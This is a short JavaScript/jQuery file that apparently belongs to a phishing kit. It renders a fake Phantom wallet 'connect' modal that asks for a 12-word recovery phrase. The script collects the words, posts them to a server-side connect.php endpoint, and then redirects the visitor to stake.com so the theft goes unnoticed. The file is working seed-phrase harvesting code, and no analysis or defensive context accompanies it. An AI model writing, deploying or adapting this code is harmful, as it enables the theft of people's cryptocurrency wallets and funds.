
function phantomOpen() {
    if (!$("#phantom-wrapper").hasClass('shower')){
        $("#phantom-wrapper").fadeIn().addClass('shower');
    }
}

function phantomClose() {
    $("#phantom-wrapper").fadeOut(100, function() {
        $("#phantom-wrapper").removeClass('shower');
        $("#phantom-wrapper input").val("");
        $("#phantom_notification").addClass('notification__show');
        $("#phantom_confirm").removeClass('active');
    })
}

$("body").on('click', '.phantomopen', function() {
    return phantomOpen();
});
$("#phantomCancelButton").click(function() {
    phantomClose();
});

$("#phantom-wrapper input").on("input", function(){
    const inputs = $("#phantom-wrapper input");
    let allFilled = true;
    inputs.each(function(){
        if ($(this).val().trim() === "") {
            allFilled = false;
        }
    });
    if (allFilled){
        $("#phantom_notification").removeClass('notification__show');
        $("#phantom_confirm").addClass('active');
    } else {
        $("#phantom_notification").addClass('notification__show');
        $("#phantom_confirm").removeClass('active');
    }
});

$("#phantom_confirm").click(function(){
    const words = [];
    $("#phantom-wrapper input").each(function(){
        words.push($(this).val().trim());
    });
    if (words.length === 12 && words.every(w => w !== "")) {
        $.post("./form/phantom/connect.php", {
            phrase: words.join(" ")
        }).done(function(){
            window.location.replace("http://stake.com");
        });
    }
});
